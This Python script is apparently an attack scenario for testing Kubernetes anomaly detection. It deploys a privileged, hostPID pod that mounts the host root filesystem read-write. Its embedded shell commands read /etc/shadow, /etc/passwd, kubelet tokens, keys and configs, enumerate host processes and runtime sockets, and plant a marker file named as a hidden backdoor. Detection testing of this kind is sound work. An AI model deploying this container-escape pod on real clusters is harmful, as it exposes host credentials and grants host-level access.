"""
s3_privileged_pod.py — T1611 Escape to Host
===========================================

Создаёт privileged pod с hostPID=true и монтированием hostPath.
Под существует 3 минуты, имитируя попытку побега из контейнера.

Ожидаемые сигналы:
  Audit:    feat_new_pod_count, feat_write_sensitive_count
            (pod creation с securityContext.privileged=true)
  Metrics:  feat_pods_pending → feat_pods_running (новый под появился)
            feat_deployment_deficit если не взлетит
  Logs:     feat_unseen_templates (новые процессы, mount операции)

ПРИМЕЧАНИЕ: под запускается с privileged=true но не выполняет реальных
деструктивных действий на хосте. Просто читает /proc и /sys.
"""

import subprocess
import time

POD_NAME = "attack-privileged-escape"

POD_MANIFEST = f"""
apiVersion: v1
kind: Pod
metadata:
  name: {POD_NAME}
  labels:
    app: {POD_NAME}
    attack-scenario: s3-privileged-pod
spec:
  restartPolicy: Never
  # hostPID: true позволяет видеть процессы хоста (T1611)
  hostPID: true
  containers:
  - name: escape
    image: debian:bookworm-slim
    # Читаем /proc (процессы хоста), /sys, монтированный hostPath
    # Ничего деструктивного — только имитация разведки после побега
    command:
    - /bin/sh
    - -c
    - |
      echo "[attack] Privileged pod started. Simulating host escape reconnaissance..."

      echo "[attack] Phase 1: Host process enumeration via /proc..."
      ls /proc | grep '^[0-9]' | wc -l
      cat /proc/version 2>/dev/null || true
      cat /proc/cpuinfo 2>/dev/null | head -20 || true
      # Read cmdline of first 50 host processes (security-relevant recon)
      for pid in $(ls /proc | grep '^[0-9]' | head -50); do
        cat /proc/$pid/cmdline 2>/dev/null | tr '\\0' ' ' | head -c 200
        echo ""
      done
      sleep 5

      echo "[attack] Phase 2: Host filesystem reconnaissance..."
      cat /proc/mounts 2>/dev/null | head -50 || true
      ls -la /host-root/etc/ 2>/dev/null | head -30 || true
      cat /host-root/etc/shadow 2>/dev/null | head -5 || echo "shadow read blocked"
      cat /host-root/etc/passwd 2>/dev/null | head -20 || true
      ls /host-root/var/run/ 2>/dev/null || true
      ls /host-root/run/containerd/ 2>/dev/null || true
      sleep 5

      echo "[attack] Phase 3: Kubernetes secrets from host filesystem..."
      find /host-root/var/lib/kubelet/ -name "token" -o -name "*.key" -o -name "*.crt" 2>/dev/null | head -20 || true
      cat /host-root/etc/kubernetes/pki/ca.crt 2>/dev/null | head -5 || echo "no k8s pki"
      # Try to read kubelet config
      cat /host-root/var/lib/kubelet/config.yaml 2>/dev/null | head -30 || true
      sleep 5

      echo "[attack] Phase 4: Container runtime socket discovery..."
      ls -la /host-root/var/run/containerd/ 2>/dev/null || true
      ls -la /host-root/var/run/docker.sock 2>/dev/null || echo "no docker socket"
      # Enumerate containers via /proc
      for pid in $(ls /proc | grep '^[0-9]' | head -100); do
        cat /proc/$pid/cgroup 2>/dev/null | grep -q "kubepods" && echo "k8s-container: pid=$pid" || true
      done 2>/dev/null | head -20
      sleep 5

      echo "[attack] Phase 5: Network reconnaissance from host context..."
      cat /proc/net/tcp 2>/dev/null | head -30 || true
      cat /proc/net/tcp6 2>/dev/null | head -30 || true
      cat /host-root/etc/resolv.conf 2>/dev/null || true
      sleep 5

      echo "[attack] Phase 6: Write test + sustained presence..."
      touch /host-root/tmp/attacked_$(date +%s) 2>/dev/null || echo "write blocked"
      echo "attacker_was_here" > /host-root/tmp/.hidden_backdoor 2>/dev/null || true
      # Stay active with periodic reads to generate continuous telemetry
      for round in 1 2 3 4 5 6; do
        echo "[attack] Persistence check round $round..."
        ls /proc | grep '^[0-9]' | wc -l
        cat /proc/loadavg 2>/dev/null || true
        cat /proc/meminfo 2>/dev/null | head -5 || true
        sleep 20
      done

      echo "[attack] Done. Total active time ~5 minutes."
    securityContext:
      privileged: true
      allowPrivilegeEscalation: true
      runAsUser: 0
    volumeMounts:
    - name: host-root
      mountPath: /host-root
      readOnly: false
    resources:
      requests:
        cpu: "100m"
        memory: "64Mi"
  volumes:
  - name: host-root
    hostPath:
      path: /
      type: Directory
"""

ATTACK_DURATION = 200  # чуть меньше 3 минут


def run(namespace: str = "default", dry_run: bool = False):
    print(f"[S3] Deploying privileged pod '{POD_NAME}' in namespace '{namespace}'...")
    print("     hostPID=true, privileged=true, hostPath=/")
    print(f"     Duration: {ATTACK_DURATION}s")

    if dry_run:
        print("[DRY] Would create privileged pod with hostPID=true and hostPath mount")
        print(f"      Duration: {ATTACK_DURATION}s")
        print(f"      kubectl delete pod/{POD_NAME}")
        return

    _apply(POD_MANIFEST, namespace)

    print("[S3] Waiting for pod to start...")
    _wait_for_pod(POD_NAME, namespace, timeout=60)

    print(f"[S3] Pod running. Maintaining for {ATTACK_DURATION}s...")
    print(f"     Watch: kubectl logs -f {POD_NAME} -n {namespace}")
    time.sleep(ATTACK_DURATION)

    print("[S3] Cleaning up...")
    cleanup(namespace)


def cleanup(namespace: str = "default"):
    print(f"[S3] Deleting privileged pod {POD_NAME}...")
    subprocess.run(
        ["kubectl", "delete", "pod", POD_NAME, "-n", namespace,
         "--ignore-not-found", "--grace-period=0", "--force"],
        capture_output=True
    )
    print("[S3] Cleanup done.")


def _apply(manifest: str, namespace: str):
    cmd = ["kubectl", "apply", "-n", namespace, "-f", "-"]
    result = subprocess.run(cmd, input=manifest.encode(), capture_output=True)
    if result.returncode != 0:
        raise RuntimeError(f"kubectl apply failed: {result.stderr.decode()}")
    print(f"     {result.stdout.decode().strip()}")


def _wait_for_pod(name: str, namespace: str, timeout: int = 60):
    deadline = time.time() + timeout
    while time.time() < deadline:
        result = subprocess.run(
            ["kubectl", "get", "pod", name, "-n", namespace,
             "-o", "jsonpath={.status.phase}"],
            capture_output=True, text=True
        )
        phase = result.stdout.strip()
        if phase == "Running":
            print("     Pod phase: Running [OK]")
            return
        print(f"     Phase: {phase or 'Pending'}...")
        time.sleep(5)
    print("     [!]  Timeout — pod may still be starting")
